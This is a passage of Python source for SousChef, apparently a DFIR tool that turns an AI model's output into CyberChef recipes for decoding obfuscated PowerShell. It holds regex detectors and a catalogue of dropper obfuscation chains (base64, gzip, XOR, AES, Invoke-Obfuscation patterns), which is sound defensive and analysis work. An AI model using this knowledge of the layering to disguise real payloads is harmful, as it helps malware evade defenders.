                "but recipe starts with 'From Base64 + Decode text' — that is the "
                "-EncodedCommand wrapper shape, NOT the -c '...' wrapper. The visible input "
                "is plaintext PowerShell; the blob is hidden inside the format-string assembly. "
                "Outer chain should be: Find / Replace ''[+]'' → Find / Replace {0}/{1}/... → "
                "Regular expression → From Base64 → Gunzip.")
        return

    if fr_count < 2:
        _signal("missing_format_string_cleanup", -25,
                "Input has PowerShell -f format-string + ''+'' concatenation obfuscation "
                f"({concat_count} ''+'' joins, {{N}} placeholders, trailing -f operator) "
                f"but recipe has only {fr_count} Find / Replace op(s). Need at least one "
                "to collapse `''+''` and one per `{N}` placeholder substitution before any "
                "base64 extraction will produce a clean blob.")
        return

    # Over-substitution: model flattened multiple independent -f operators into
    # one global substitution table. Each -f is scoped to its own parenthesized
    # expression; only the one attached to the long base64 chunk matters. The
    # extras are harmless to the base64 (no effect on the regex extraction) but
    # bloat the recipe and the CyberChef URL.
    if fr_count >= 8:
        _signal("over_substitution", -10,
                f"Recipe has {fr_count} Find / Replace ops for format-string cleanup — likely "
                "over-substituting. Each `-f` operator in PowerShell is scoped to its own "
                "parenthesized expression; only the `-f` attached to the long base64 chunk "
                "matters (typically just `{0}` and `{1}`). The extras are no-ops on the base64 "
                "but bloat the recipe and the CyberChef URL.",
                action="Disable the Find / Replace ops for `{2}` through `{N}` — only `''+''`, `{0}`, and `{1}` are needed for the long base64 chunk. Output won't change; URL will be much shorter.")


def extract_blob(user_input: str, recipe: list) -> str:
    """
    Try to extract just the encoded blob from surrounding script syntax.
    Falls back to the full input if no blob can be isolated.
    Uses the first recipe op to decide what pattern to look for.
    """
    import re
    first_op = recipe[0].get("op", "") if recipe else ""

    # Recipes that are designed to operate on the full input — entity decoding,
    # in-place text transforms — never need blob extraction. Passing the full
    # script as input is intentional, not a fallback.
    if first_op == "From HTML Entity":
        _signal("blob_intentional_full", 0,
                "Recipe leads with From HTML Entity — passing full input is "
                "intentional (the op decodes entities in-place; surrounding "
                "script text passes through unchanged)",
                summary="Blob extraction: handled by recipe (From HTML Entity in-place)")
        return user_input.strip()

    if first_op == "From Base64" or (len(recipe) > 1 and recipe[0].get("op") == "Regular expression" and recipe[1].get("op") == "Reverse"):
        # Invoke-Obfuscation COMPRESS: reversed base64 inside FromBase64String('[[-1..-N]])
        m = re.search(r"FromBase64String\(\\?['\"]([A-Za-z0-9+/=]+)\\?['\"]\s*\[\[-1\.\.-\d+\]\]\)", user_input)
        if m:
            blob = m.group(1).strip()
            _signal("blob_isolated", 0, f"Extracted reversed base64 blob from COMPRESS pattern ({len(blob)} chars)")
            return blob

    # Find / Replace pattern — extract just the obfuscated blob variable
    if first_op == "Find / Replace":
        import re as _re_fr

        # Format-string + concat case: blob is split across many `''+''` joins
        # with `{N}` placeholders, reassembled at runtime by a trailing `-f`
        # operator. The recipe's own Find / Replace + Regex chain handles
        # extraction — passing the full input is intentional, not a fallback.
        # Same signature as detect_format_string_obfuscation.
        if (len(_re_fr.findall(r"''\s*\+\s*''", user_input)) >= 3
                and _re_fr.search(r"\{[0-9]\}", user_input)
                and _re_fr.search(r"\)\s*-f\s*'", user_input)):
            _signal("blob_intentional_full", 0,
                    "Recipe begins with Find / Replace cleanup of format-string "
                    "concatenation — passing full input is intentional (the recipe "
                    "performs extraction itself via the trailing Regular expression op)",
                    summary="Blob extraction: handled by recipe (Find / Replace + Regex chain)")
            return user_input.strip()

        # Look for $s = '...' or $encoded = '...' etc.
        m = _re_fr.search(r"""\$\w+\s*=\s*['"]([A-Za-z0-9+/=@!#%^&*_~|<>?,;: -]+)['"]""", user_input)
        if m:
            blob = m.group(1).strip()
            _signal("blob_isolated", 0, f"Extracted substitution-obfuscated blob from variable assignment ({len(blob)} chars)")
            return blob

    # AES check must come before generic From Base64 — $key/$iv would be matched first otherwise
    if any(s.get("op") == "AES Decrypt" for s in recipe):
        # Try to find $enc assignment specifically — that's the ciphertext, not $key or $iv
        m = re.search(r"\$enc\s*=\s*\[.*?FromBase64String\(\\?['\"]([A-Za-z0-9+/=]+)\\?['\"]\)", user_input, re.IGNORECASE)
        if m:
            blob = m.group(1).strip()
            _signal("blob_isolated", 0, f"Extracted AES ciphertext blob from $enc ({len(blob)} chars)")
            return blob
        # Fallback: longest base64 blob is most likely the ciphertext
        blobs = re.findall(r"FromBase64String\(\\?['\"]([A-Za-z0-9+/=]+)\\?['\"]\)", user_input)
        if blobs:
            blob = max(blobs, key=len)
            _signal("blob_isolated_fallback", -3, f"Used longest base64 blob as AES ciphertext ({len(blob)} chars) — couldn't isolate $enc specifically")
            return blob

    # ChaCha / Salsa20 — same shape as AES: $key, $nonce, $data are separate
    # base64 assignments; the ciphertext lives in $data (or $enc/$ct/$cipher).
    # Avoid grabbing $key (32 bytes) or $nonce (8/12 bytes) by preferring named
    # assignment, then falling back to the longest base64 blob.
    if any(s.get("op") in ("ChaCha", "Salsa20", "ChaCha20Poly1305") for s in recipe):
        m = re.search(r"\$(?:data|enc|ct|cipher|ciphertext)\s*=\s*\[.*?FromBase64String\(\\?['\"]([A-Za-z0-9+/=]+)\\?['\"]\)", user_input, re.IGNORECASE)
        if m:
            blob = m.group(1).strip()
            _signal("blob_isolated", 0, f"Extracted stream-cipher ciphertext blob from variable ({len(blob)} chars)")
            return blob
        blobs = re.findall(r"FromBase64String\(\\?['\"]([A-Za-z0-9+/=]+)\\?['\"]\)", user_input)
        if blobs:
            blob = max(blobs, key=len)
            _signal("blob_isolated_fallback", -3, f"Used longest base64 blob as stream-cipher ciphertext ({len(blob)} chars) — couldn't isolate $data specifically")
            return blob

    # Hex with separators in variable assignment: $h = '3B-5C-0D-2E-...-58' (or spaces/colons)
    # Triggers whenever any op in the recipe is From Hex — the leading op may be
    # Find / Replace, Regular expression, or From Hex itself.
    if any(s.get("op") == "From Hex" for s in recipe):
        m = re.search(r"""\$\w+\s*=\s*['"]([0-9A-Fa-f]{2}(?:[-:\s][0-9A-Fa-f]{2})+)['"]""", user_input)
        if m:
            blob = m.group(1).strip()
            _signal("blob_isolated", 0, f"Extracted hex-with-separators blob from variable ({len(blob)} chars)")
            return blob

    if first_op == "From Base64" or first_op == "URL Decode":
        # Variable assignment pattern: $enc = 'blob' where blob is later passed to FromBase64String.
        # Char class includes % to handle URL-encoded base64 (%3D for =, %2F for /, %2B for +)
        # — common in HTTP-captured payloads where the blob was URL-encoded in transit.
        import re as _re_var
        m = _re_var.search(r"""\$\w+\s*=\s*'([A-Za-z0-9+/=%]+)'""", user_input)
        if m and len(m.group(1)) > 20:
            blob = m.group(1).strip()
            _signal("blob_isolated", 0, f"Extracted base64 blob from variable assignment ({len(blob)} chars)")
            return blob

        # PowerShell: ::FromBase64String("...") or ::FromBase64String('...')
        # `\\?` allows escaped quotes (`\"BLOB\"`) — common when the analyst pastes
        # a `cmd /c "powershell -c ..."`-style command line where the inner
        # double-quotes were escaped for the outer command interpreter.
        m = re.search(r'FromBase64String\(\\?["\']([A-Za-z0-9+/=\s]+)\\?["\']\)', user_input)
        if m:
            blob = m.group(1).strip()
            _signal("blob_isolated", 0, f"Extracted base64 blob from FromBase64String() ({len(blob)} chars)")
            return blob

        # PowerShell -EncodedCommand / -enc
        m = re.search(r'(?:-EncodedCommand|-enc(?:odedCommand)?)\s+([A-Za-z0-9+/=]+)', user_input, re.IGNORECASE)
        if m:
            blob = m.group(1).strip()
            _signal("blob_isolated", 0, f"Extracted base64 blob from -EncodedCommand ({len(blob)} chars)")
            return blob

        # Bare base64 string (the entire input is just the blob)
        stripped = user_input.strip()
        if re.fullmatch(r'[A-Za-z0-9+/=\s]+', stripped):
            _signal("blob_isolated", 0, "Input appears to be a bare base64 blob — using as-is")
            return stripped

    elif first_op == "From Hex":
        # Common hex blob patterns: 0x4d,0x5a or 4d 5a 90 or 4D5A...
        m = re.search(r'((?:0x[0-9a-fA-F]{2}[,\s]*)+)', user_input)
        if m:
            blob = m.group(1).strip()
            _signal("blob_isolated", 0, f"Extracted hex blob ({len(blob)} chars)")
            return blob

    elif first_op in ("URL Decode",):
        # URL encoded blob — look for %xx sequences
        m = re.search(r'(%[0-9a-fA-F]{2}[^\s"\'<>]*)', user_input)
        if m:
            blob = m.group(0).strip()
            _signal("blob_isolated", 0, f"Extracted URL-encoded blob ({len(blob)} chars)")
            return blob

    # Recipe leads with Regular expression (and isn't the COMPRESS pattern handled
    # at the top of this function). The regex is consuming the full script — that's
    # intentional, not a fallback. Used for plaintext string-concat extraction,
    # bracketed [char] patterns, etc.
    if first_op == "Regular expression":
        _signal("blob_intentional_full", 0,
                "Recipe leads with Regular expression — passing full script as input (intentional)",
                summary="Blob extraction: handled by recipe (Regular expression first op)")
        return user_input.strip()

    # Fallback — return full input, CyberChef will process it with remove_non_alphabet_chars
    _signal("blob_fallback", -25, "Could not isolate blob — passing full input to CyberChef")
    return user_input


def build_cyberchef_url(recipe: list, input_data: str = "", base: str = CYBERCHEF_BASE) -> str:
    """Construct a CyberChef URL with the recipe and optional input pre-loaded.
    `base` defaults to the public hosted CyberChef but can be overridden (typically
    via the `--cyberchef` CLI flag) to point at a self-hosted instance for
    air-gapped or high-sensitivity engagements."""
    recipe_str  = json.dumps(recipe)
    recipe_enc  = urllib.parse.quote(recipe_str, safe="")

    if input_data:
        input_b64  = base64.b64encode(input_data.encode()).decode()
        input_part = f"&input={urllib.parse.quote(input_b64, safe='')}"
    else:
        input_part = ""

    if not base.endswith("/"):
        base = base + "/"
    return f"{base}#recipe={recipe_enc}{input_part}"


def validate_recipe_static(recipe: list) -> list:
    """
    Deep static validation of the (already-normalized) recipe. Returns a list of
    (severity, op_index, op_name, message) tuples. Severity is "error" (CyberChef
    will reject or misbehave) or "warn" (looks suspicious, may still run).

    Catches model hallucinations the simple op-name check in validate_recipe()
    misses: malformed toggleStrings, non-hex hex strings, AES key/IV length,
    uncompilable regex, out-of-range From Charcode base, etc.
    """
    import re as _re
    issues: list = []

    HEX_OPTIONS    = {"Hex", "UTF8", "Latin1", "Base64", "Decimal", "Base32"}
    AES_MODES      = {"CBC", "CFB", "OFB", "CTR", "ECB", "GCM"}
    XOR_SCHEMES    = {"Standard", "Input differential", "Output differential"}
    FR_OPTIONS     = {"Regex", "Simple string", "Extended (\\n, \\t, \\x...)"}

    def is_hex(s: str) -> bool:
        return bool(s) and all(c in "0123456789abcdefABCDEF" for c in s)

    def check_toggle(arg, idx, op, label, allowed=None):
        if not isinstance(arg, dict):
            issues.append(("error", idx, op, f"{label} must be a toggleString {{option, string}}, got {type(arg).__name__}"))
            return False
        if "option" not in arg or "string" not in arg:
            issues.append(("error", idx, op, f"{label} toggleString missing 'option' or 'string' key"))
            return False
        if allowed and arg["option"] not in allowed:
            issues.append(("warn", idx, op, f"{label} option {arg['option']!r} not in {sorted(allowed)}"))
        return True

    for i, step in enumerate(recipe):
        op   = step.get("op", "")
        args = step.get("args")

        if op not in KNOWN_OPS:
            issues.append(("error", i, op, "unknown op (not in KNOWN_OPS catalog)"))
            continue

        if op == "XOR":
            if not isinstance(args, list) or len(args) < 1:
                issues.append(("error", i, op, "expected [toggleString, scheme, null_preserving]"))
                continue
            if check_toggle(args[0], i, op, "key", HEX_OPTIONS):
                if args[0].get("option") == "Hex" and not is_hex(args[0].get("string", "")):
                    issues.append(("error", i, op, f"key option=Hex but string {args[0].get('string','')!r} is not valid hex"))
            if len(args) > 1 and args[1] not in XOR_SCHEMES:
                issues.append(("warn", i, op, f"scheme {args[1]!r} not recognized"))

        elif op in ("AES Decrypt", "AES Encrypt"):
            if not isinstance(args, list) or len(args) < 2:
                issues.append(("error", i, op, "expected [key, iv, mode, input_fmt, output_fmt, ...]"))
                continue
            check_toggle(args[0], i, op, "key", HEX_OPTIONS)
            check_toggle(args[1], i, op, "iv",  HEX_OPTIONS)
            mode = args[2] if len(args) > 2 else ""
            if mode and mode not in AES_MODES:
                issues.append(("warn", i, op, f"mode {mode!r} not in {sorted(AES_MODES)}"))
            if isinstance(args[0], dict) and args[0].get("option") == "Hex":
                ks = args[0].get("string", "")
                if not is_hex(ks):
                    issues.append(("error", i, op, f"key option=Hex but string is not hex: {ks!r}"))
                else:
                    bytelen = len(ks) // 2
                    if bytelen not in (16, 24, 32):
                        issues.append(("error", i, op, f"key length {bytelen} bytes — AES requires 16, 24, or 32"))
            if isinstance(args[1], dict) and args[1].get("option") == "Hex":
                ivs = args[1].get("string", "")
                if ivs and not is_hex(ivs):
                    issues.append(("error", i, op, f"iv option=Hex but string is not hex: {ivs!r}"))
                elif ivs and len(ivs) // 2 != 16 and mode != "ECB":
                    issues.append(("error", i, op, f"iv length {len(ivs)//2} bytes — AES requires 16 (or empty for ECB)"))

        elif op == "RC4":
            if not isinstance(args, list) or len(args) < 1:
                issues.append(("error", i, op, "expected [passphrase_toggleString, input_fmt, output_fmt]"))
                continue
            check_toggle(args[0], i, op, "passphrase", HEX_OPTIONS)

        elif op == "From Base64":
            if not isinstance(args, dict):
                issues.append(("warn", i, op, f"args should be a dict after normalization, got {type(args).__name__}"))

        elif op == "From Hex":
            if not isinstance(args, dict):
                issues.append(("warn", i, op, f"args should be a dict after normalization, got {type(args).__name__}"))

        elif op == "Regular expression":
            if not isinstance(args, list) or len(args) < 2:
                issues.append(("error", i, op, "expected 9 positional args"))
                continue
            regex = args[1]
            if not isinstance(regex, str) or not regex:
                issues.append(("error", i, op, f"regex pattern (arg[1]) is empty or wrong type: {regex!r}"))
            else:
                try:
                    _re.compile(regex)
                except _re.error as e:
                    issues.append(("error", i, op, f"regex {regex!r} does not compile: {e}"))

        elif op == "From Charcode":
            if not isinstance(args, list) or len(args) < 2:
                issues.append(("error", i, op, "expected [delimiter, base]"))
                continue
            base = args[1]
            if not isinstance(base, int) or not (2 <= base <= 36):
                issues.append(("error", i, op, f"base {base!r} must be an integer in 2..36"))

        elif op == "Find / Replace":
            if not isinstance(args, list) or len(args) < 2:
                issues.append(("error", i, op, "expected 6 positional args"))
                continue
            check_toggle(args[0], i, op, "find", FR_OPTIONS)
            if isinstance(args[0], dict) and args[0].get("option") == "Regex":
                pat = args[0].get("string", "")
                if not pat:
                    issues.append(("warn", i, op, "find regex is empty"))
                else:
                    try:
                        _re.compile(pat)
                    except _re.error as e:
                        issues.append(("error", i, op, f"find regex {pat!r} does not compile: {e}"))

        elif op == "Raw Inflate":
            if not isinstance(args, list) or len(args) < 5:
                issues.append(("warn", i, op, "expected 5 positional args after normalization"))

        elif op in ("Gunzip", "Zlib Inflate", "Bzip2 Decompress"):
            if not isinstance(args, dict) or args:
                issues.append(("warn", i, op, "expected empty {} args"))

    # Redundant encoder/decoder pairs (recorded as a signal already, but surface
    # them here so --validate's report shows them too).
    for i in range(len(recipe) - 1):
        a = recipe[i].get("op", "")
        b = recipe[i + 1].get("op", "")
        if (a, b) in REDUNDANT_PAIRS:
            issues.append(("error", i, a, f"redundant encoder/decoder pair: {a} → {b} is a no-op round-trip"))

    return issues


def print_static_validation(issues: list) -> None:
    """Pretty-print static validator output."""
    print(f"\n{_bold('Static Validation')}")
    if not issues:
        print(f"  {_ok('[OK]')} No issues found.\n")
        return

    errors = [x for x in issues if x[0] == "error"]
    warns  = [x for x in issues if x[0] == "warn"]
    for sev, idx, op, msg in issues:
        tag = _fail("[FAIL]") if sev == "error" else _warn("[WARN]")
        print(f"  {tag} {idx:2}. {op}: {msg}")
    print(f"  {_dim(f'── {len(errors)} error(s), {len(warns)} warning(s) ──')}")
    if errors:
        print(f"  {_warn('Recipe is unlikely to run cleanly in CyberChef as-is.')}")
    print()


# ─────────────────────────────────────────────
# CONFIDENCE
# ─────────────────────────────────────────────

# Canonical chain patterns. Matched against the recipe's "core" (with prefix/structural
# ops like Reverse, Regular expression, Find / Replace stripped out). Either an exact
# core match or an ends-with match counts.
_KNOWN_PATTERNS = [
    # 5-op: PowerShell -EncodedCommand wrapping inner chains
    (("From Base64", "Decode text", "Regular expression", "From Base64", "XOR"), "PowerShell -EncodedCommand wrapping base64+XOR"),
    (("From Base64", "Decode text", "Regular expression", "From Base64", "Gunzip"), "PowerShell -EncodedCommand wrapping base64+gzip"),

    # 3-op: classic multi-layer droppers (most common DFIR chains)
    (("From Base64", "Gunzip", "XOR"),       "base64 + gzip + XOR"),
    (("From Base64", "XOR", "Gunzip"),       "base64 + XOR + gzip"),
    (("From Base64", "Raw Inflate", "XOR"),  "base64 + raw deflate + XOR"),
    (("From Base64", "AES Decrypt", "Gunzip"),"base64 + AES + gzip"),
    (("From Base64", "RC4", "Gunzip"),       "base64 + RC4 + gzip"),
    (("From Hex", "XOR", "Gunzip"),          "hex + XOR + gzip"),

    # 2-op: standard chains
    (("From Base64", "Decode text"),     "PowerShell -EncodedCommand (UTF-16LE)"),
    (("From Base64", "Gunzip"),          "base64 + gzip"),
    (("From Base64", "Raw Inflate"),     "base64 + raw deflate"),
    (("From Base64", "Zlib Inflate"),    "base64 + zlib"),
    (("From Base64", "XOR"),             "base64 + XOR"),
    (("From Base64", "RC4"),             "base64 + RC4"),
    (("From Base64", "AES Decrypt"),     "base64 + AES"),
    (("From Hex", "XOR"),                "hex shellcode + XOR"),
    (("From Charcode",),                 "[char] decimal charcode"),
]

_PREFIX_OPS = {"Reverse", "Regular expression", "Find / Replace"}


def detect_known_pattern(recipe: list):
    """Return a label for the matched canonical chain, or None."""
    ops = [step.get("op") for step in recipe]
    if not ops:
        return None
    core = tuple(op for op in ops if op not in _PREFIX_OPS)
    full = tuple(ops)
    for pattern, label in _KNOWN_PATTERNS:
        if pattern == full or pattern == core:
            return label
        if len(pattern) <= len(core) and core[-len(pattern):] == pattern:
            return label
    return None


def compute_confidence(recipe: list, unknown_ops: list, static_issues=None) -> dict:
    """
    Aggregate recorded signals + end-of-run observations into a single report.
    Score starts at 100 and is clamped to [0, 100]. Tier: HIGH ≥ 80, MEDIUM ≥ 50, else LOW.
    Returns {"tier", "score", "items"} where items is a list of (kind, message) for display.
    kind ∈ {"good", "bad"}.
    """
    score = 100
    items: list = []
    actions: list = []

    for sig in _SIGNALS:
        score += sig["impact"]
        # Use the terse `summary` (when provided) for the confidence list;
        # fall back to the full `msg`. Verbose mode always shows the full msg.
        text = sig["msg"] if _VERBOSE else (sig.get("summary") or sig["msg"])
        items.append(("good" if sig["impact"] >= 0 else "bad", text))
        if sig.get("action"):
            actions.append(sig["action"])

    if unknown_ops:
        score -= 20 * len(unknown_ops)
        items.append(("bad", f"{len(unknown_ops)} unknown op name(s): {unknown_ops}"))
    else:
        items.append(("good", f"all {len(recipe)} op name(s) validated against catalog"))

    if static_issues is not None:
        errs  = [x for x in static_issues if x[0] == "error"]
        warns = [x for x in static_issues if x[0] == "warn"]
        if errs:
            score -= 10 * len(errs)
            items.append(("bad", f"static validation: {len(errs)} error(s)"))
        if warns:
            score -= 3 * len(warns)
            items.append(("bad", f"static validation: {len(warns)} warning(s)"))
        if not errs and not warns:
            items.append(("good", "static validation clean"))

    n = len(recipe)
    if n == 0:
        score -= 60
        items.append(("bad", "recipe is empty"))
    elif n > 8:
        score -= 5
        items.append(("bad", f"recipe is unusually long ({n} ops) — model may be over-decoding"))

    pattern = detect_known_pattern(recipe)
    if pattern:
        score += 5
        items.append(("good", f"chain matches known pattern: {pattern}"))

    score = max(0, min(100, score))
    if   score >= 80: tier = "HIGH"
    elif score >= 50: tier = "MEDIUM"
    else:             tier = "LOW"

    return {"tier": tier, "score": score, "items": items, "actions": actions}


def print_confidence(report: dict) -> None:
    tier  = report["tier"]
    score = report["score"]
    color = _ok if tier == "HIGH" else (_warn if tier == "MEDIUM" else _fail)
    print(f"\n{_bold('Confidence:')} {color(tier)} {_dim(f'({score}/100)')}")
    for kind, msg in report["items"]:
        mark = _ok("✓") if kind == "good" else _fail("✗")
        print(f"  {mark} {msg}")
    print()


def is_comment_only_recipe(recipe: list) -> bool:
    """A recipe is "Comment-only" when SousChef has detected the input is out of
    scope and produced a single Comment op as the deliverable (e.g. cmd.exe
    DOSfuscation). The Comment text IS the output — there's no encoded blob
    to bake, so generating a CyberChef URL just adds friction (analyst has to
    click through to read text the terminal could show directly)."""
    return len(recipe) == 1 and recipe[0].get("op") == "Comment"


def print_comment_notice(recipe: list) -> None:
    """Render a Comment-only recipe's text as the primary terminal output,
    in lieu of a CyberChef URL. Wraps to terminal width."""
    import shutil, textwrap
    args = recipe[0].get("args", [])
    text = args[0] if args and isinstance(args[0], str) else "(empty Comment)"
    width = max(60, min(100, shutil.get_terminal_size((80, 20)).columns - 4))
    print(f"\n{_bold(_warn('Notice from SousChef:'))}")
    for line in textwrap.wrap(text, width=width, break_long_words=False,
                              break_on_hyphens=False, replace_whitespace=False):
        print(f"  {line}")
    print()
    print(_dim("  (No CyberChef URL generated — SousChef cannot produce a useful recipe for this input.)"))


def print_next_steps(report: dict) -> None:
    """Render the actionable subset of confidence signals as imperatives.
    Called after the URL block so the action items are the last thing on screen."""
    actions = report.get("actions") or []
    if not actions:
        return
    print(f"\n{_bold(_warn('Next steps in CyberChef:'))}")
    for a in actions:
        print(f"  {_warn('→')} {a}")
    print()


def summarize_op(step: dict) -> str:
    """One-line summary of an op's salient args (key, regex, mode, encoding...)."""
    op   = step.get("op", "")
    args = step.get("args", {})

    def _toggle(a):
        if isinstance(a, dict) and "option" in a and "string" in a:
            s = a["string"]
            return f"{a['option']}:{s if len(s) <= 20 else s[:17] + '…'}"
        return None

    if not args or args == {}:
        return op

    if op == "XOR" and isinstance(args, list) and args:
        t = _toggle(args[0])
        return f"{op} [{t}]" if t else op

    if op in ("AES Decrypt", "AES Encrypt") and isinstance(args, list) and len(args) >= 3:
        k = _toggle(args[0]) or "?"
        iv = _toggle(args[1]) or "?"
        mode = args[2]
        return f"{op} {mode} key={k} iv={iv}"

    if op == "RC4" and isinstance(args, list) and args:
        t = _toggle(args[0])
        return f"{op} [{t}]" if t else op

    if op == "Decode text" and isinstance(args, list) and args:
        return f"{op} [{args[0]}]"

    if op == "Find / Replace" and isinstance(args, list) and len(args) >= 2:
        t = _toggle(args[0])
        repl = args[1]
        return f"{op} [{t} → {repl!r}]" if t else op

    if op == "Regular expression" and isinstance(args, list) and len(args) >= 2:
        regex = str(args[1])
        return f"{op} [{regex if len(regex) <= 30 else regex[:27] + '…'}]"

    if op == "From Charcode" and isinstance(args, list) and len(args) >= 2:
        return f"{op} [{args[0]}, base={args[1]}]"

    if op == "From Hex" and isinstance(args, list) and args:
        return f"{op} [{args[0]}]"
    if op == "From Hex" and isinstance(args, dict):
        # Pre-normalization fallback (rarely hit — normalize_recipe_args runs first)
        return f"{op} [{args.get('delimiter', 'Auto')}]"

    if op == "Reverse" and isinstance(args, list) and args:
        return f"{op} [{args[0]}]"

    return op


def print_recipe(recipe: list):
    """Compact recipe printout. Use --verbose for the full per-op arg dump."""
    print(f"\n{_bold('Recipe')} ({len(recipe)} ops)")
    if _VERBOSE:
        for i, step in enumerate(recipe, 1):
            raw_args = step.get("args", {})
            if isinstance(raw_args, dict):
                args_str = ", ".join(f"{k}={v}" for k, v in raw_args.items())
            else:
                args_str = ", ".join(str(a) for a in raw_args)
            print(f"  {i:2}. {step['op']}" + (f"  ({args_str})" if args_str else ""))
    else:
        for i, step in enumerate(recipe, 1):
            print(f"  {_dim(f'{i:2}.')} {summarize_op(step)}")
    print()


# ─────────────────────────────────────────────
# MAIN
# ─────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(description="SousChef - AI-powered CyberChef recipe generator for DFIR deobfuscation")
    parser.add_argument("--model",    default=DEFAULT_MODEL, help=f"Ollama model to use (default: {DEFAULT_MODEL})")
    parser.add_argument("--cyberchef", default=CYBERCHEF_BASE, metavar="URL", help=f"CyberChef base URL — point at a self-hosted instance for air-gapped use (default: {CYBERCHEF_BASE})")
    parser.add_argument("--input",    help="Obfuscated input string (or omit to read from stdin)")
    parser.add_argument("--file",     help="Read obfuscated input from a file")
    parser.add_argument("--no-url",   action="store_true", help="Don't generate CyberChef URL")
    parser.add_argument("--validate", action="store_true", help="Run deeper static checks on the recipe (arg shapes, hex/base64 keys, AES key length, regex compile, etc.)")
    parser.add_argument("-v", "--verbose", action="store_true", help="Expand confidence-list signals to full prose and show full per-op arg breakdown")
    parser.add_argument("--print-json", action="store_true", help="Print the raw recipe JSON to stdout")
    parser.add_argument("--save-json",  metavar="PATH", help="Write the raw recipe JSON to PATH")
    parser.add_argument("--no-copy",  action="store_true", help="Don't copy the CyberChef URL to clipboard")
    parser.add_argument("--open",     action="store_true", dest="open_browser", help="Open the CyberChef URL in your default browser")
    args = parser.parse_args()

    global _VERBOSE
    _VERBOSE = args.verbose
    _SIGNALS.clear()

    # Get input
    if args.file:
        with open(args.file, "r") as f:
            user_input = f.read()
    elif args.input:
        user_input = args.input
    elif not sys.stdin.isatty():
        user_input = sys.stdin.read()
    else:
        print("Paste obfuscated input (Ctrl+D when done):")
        user_input = sys.stdin.read()

    if not user_input.strip():
        print(f"{_fail('[ERROR]')} No input provided.")
        sys.exit(1)

    print(f"{_dim(f'[*] Querying {args.model} via Ollama…')}")
    raw = query_ollama(args.model, user_input)

    recipe = parse_recipe(raw)
    if recipe is None:
        sys.exit(1)

    recipe = sanitize_recipe(recipe)
    recipe = normalize_recipe_args(recipe)
    detect_redundant_pairs(recipe)             # always-on, records signals for confidence
    detect_potential_short_stop(recipe)        # heuristic: stopped at Decode text after wrapper
    detect_missing_xor(user_input, recipe)     # heuristic: previews outer wrapper, flags missing XOR
    detect_missing_rot13(user_input, recipe)   # heuristic: previews outer wrapper, flags missing ROT13
    detect_bare_blob_rot13(user_input, recipe) # heuristic: bare blob — speculatively decodes ROT13(input) and checks for compression magic
    detect_format_string_obfuscation(user_input, recipe)  # heuristic: -c '...' with -f format-string + ''+'' concat
    detect_spurious_utf16_decode(user_input, recipe)      # heuristic: Decode text UTF-16LE after deflate/gunzip when source is ASCII
    detect_cmd_dosfuscation(user_input, recipe)           # heuristic: Bohannon-style cmd.exe DOSfuscation (out of scope)
    detect_missing_charcode(user_input, recipe)           # heuristic: decimal byte array but recipe lacks From Charcode

    _, unknown_ops = validate_recipe(recipe)

    print_recipe(recipe)

    static_issues = None
    if args.validate:
        static_issues = validate_recipe_static(recipe)
        print_static_validation(static_issues)

    # extract_blob records blob_isolated / blob_fallback signals — must run before
    # compute_confidence reads _SIGNALS. Skip for Comment-only recipes (no blob
    # to extract — the recipe is a notice to the analyst, not a decode chain).
    comment_only = is_comment_only_recipe(recipe)
    blob = extract_blob(user_input, recipe) if (not args.no_url and not comment_only) else None

    # Sanity-check: simulate the final recipe in Python and flag if the output
    # looks like noise. Runs after extract_blob so we test the same blob+recipe
    # combination CyberChef will execute. Conservative — bails on anything it
    # can't simulate exactly, so it only fires when we have high confidence.
    detect_garbage_after_decrypt(blob, recipe)

    confidence_report = compute_confidence(recipe, unknown_ops, static_issues)
    print_confidence(confidence_report)

    # Save / print raw JSON before the URL so the URL stays the last thing on screen.
    if args.save_json:
        try:
            with open(args.save_json, "w") as f:
                json.dump(recipe, f, indent=2)
            print(f"{_ok('[OK]')} Wrote recipe JSON to {args.save_json}")
        except OSError as e:
            print(f"{_fail('[ERROR]')} Could not write {args.save_json}: {e}")

    if args.print_json:
        print(f"\n{_bold('Raw Recipe JSON')}")
        print(json.dumps(recipe, indent=2))

    if comment_only:
        # Out-of-scope handoff: the Comment text is the deliverable. Surface it
        # directly in the terminal instead of routing the analyst through a
        # CyberChef tab to read it.
        print_comment_notice(recipe)
    elif not args.no_url:
        url = build_cyberchef_url(recipe, blob, base=args.cyberchef)

        copied = (not args.no_copy) and copy_to_clipboard(url)
        opened = False
        if args.open_browser:
            try:
                opened = webbrowser.open(url)
            except Exception:
                opened = False

        print(f"\n{_bold('CyberChef URL')}")
        print(url)
        notes = []
        if copied:        notes.append(_ok("copied to clipboard"))
        elif not args.no_copy: notes.append(_dim("clipboard copy unavailable"))
        if opened:        notes.append(_ok("opened in browser"))
        elif args.open_browser: notes.append(_dim("could not open browser"))
        if notes:
            print(_dim("  → ") + _dim(", ").join(notes))
        print()

    # Print actionable next steps last so they're the bottom-most thing on screen
    # — analyst tabs back from the browser and the action is right there.
    print_next_steps(confidence_report)


if __name__ == "__main__":
    main()


# ─────────────────────────────────────────────
# APPENDIX: How to pull the full op catalog from CyberChef
# ─────────────────────────────────────────────
# If you clone the CyberChef repo you can extract all op names with:
#
#   ls src/core/operations/ | sed 's/\.mjs//'
#
# Or from the built bundle, the OperationConfig export gives you names + args.
# Keeping KNOWN_OPS updated from there will improve validation accuracy.
